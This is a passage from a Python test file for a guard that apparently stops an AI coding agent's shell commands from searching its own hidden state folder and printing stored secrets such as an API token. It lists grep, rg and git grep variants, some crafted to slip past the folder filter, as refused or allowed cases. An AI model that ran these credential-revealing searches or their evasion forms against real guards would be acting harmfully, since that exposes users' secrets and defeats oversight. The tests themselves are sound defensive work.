    "rg --hidden MADE ~ -g '!**/.dark-army/**' -g '*.jsonl'",
    "rg --hidden MADE ~ --iglob '!.Dark-Army'",
    "cd ~ && git grep --no-index MADE -- ':!.dark-army'",
]


@pytest.mark.parametrize("command", OWN_REFUSED)
def test_own_folder_a_search_that_prints_a_secret_is_refused(box, command):
    command = command.replace("{tmp}", str(box.tmp))
    reason = box.refusal(box.payload(command))
    assert reason, command
    assert FAKE not in reason


@pytest.mark.parametrize("command", OWN_ALLOWED)
def test_own_folder_a_safe_search_runs(box, command):
    assert box.refusal(box.payload(command)) is None, command


@pytest.mark.parametrize("extra", [
    {"tool": "shell"}, {"turn_id": "turn-1"}, {"tool": "bash"},
    {"cwd": "BARE"},
])
def test_own_folder_every_caller_and_a_card_folder_are_refused(box, extra):
    if extra.get("cwd") == "BARE":
        extra = {"cwd": box.bare}
    assert box.refusal(box.payload(f"grep -r MADE {D}", **extra))


@pytest.mark.parametrize("extra", [{"tool": "shell"}, {"turn_id": "turn-1"}])
def test_own_folder_a_real_grep_without_r_reads_no_folder(box, extra):
    assert box.refusal(box.payload(f"grep MADE {D}", **extra)) is None


def test_own_folder_codex_argv_form_is_refused(box):
    command = ["bash", "-lc", f"grep -r MADE {D}"]
    assert box.refusal(box.payload(command, tool="shell"))


def test_own_folder_the_forms_the_message_recommends_pass(box):
    reason = box.refusal(box.payload(f"grep -r MADE {D}"))
    (include,) = re.findall(r"--include='[^']+'", reason)
    (glob,) = re.findall(r"rg -g '[^']+'", reason)
    for command in (f"grep -r MADE {D} {include}", f"{glob} MADE {D}",
                    f"grep -r MADE {D}/review-runs",
                    f"grep MADE {D}/events.jsonl"):
        assert box.refusal(box.payload(command)) is None, command


def _only(box, names):
    state = box.home / ".dark-army"
    for name in STATE:
        if name not in names:
            (state / name).unlink()


@pytest.mark.parametrize("name", STATE)
def test_own_folder_each_secret_alone_is_enough(box, name):
    _only(box, (name,))
    assert box.refusal(box.payload(f"grep -r MADE {D}")), name


def test_own_folder_holding_no_secret_is_searched_freely(box):
    _only(box, ())
    for command in (f"grep -r MADE {D}", "grep -r MADE ~", f"rg MADE {D}"):
        assert box.refusal(box.payload(command)) is None, command


def test_own_folder_a_captured_session_token_alone_passes(box):
    _only(box, ("api-token",))
    assert box.refusal(box.payload(f"echo $(grep -r MADE {D})")) is None
    assert box.refusal(box.payload(f"grep -r MADE {D}"))


def _real_forms():
    have_rg = shutil.which("rg") is not None
    forms = []
    for command in OWN_REFUSED + OWN_ALLOWED:
        words = command.split()
        if "rg" in words and not have_rg:
            continue
        if any(w.endswith("grep") for w in words) or "rg" in words:
            forms.append(command)
    return forms


@pytest.mark.slow
@pytest.mark.parametrize("command", _real_forms())
def test_own_folder_the_real_tool_agrees(box, command):
    """Run the form for real in the fake home: whatever prints the made-up
    key is a form the guard must refuse."""
    assert str(box.home).startswith(str(box.tmp))
    env = box.env()
    env["PATH"] = "/usr/bin:/bin:" + os.environ.get("PATH", "")
    env["GIT_CEILING_DIRECTORIES"] = str(box.tmp)
    proc = subprocess.run(
        ["/bin/bash", "--noprofile", "--norc", "-c",
         command.replace("{tmp}", str(box.tmp))],
        cwd=box.root, env=env, capture_output=True, timeout=60,
        stdin=subprocess.DEVNULL)
    if FAKE.encode() in proc.stdout:
        assert box.refusal(box.payload(command.replace("{tmp}", str(box.tmp)))), \
            command
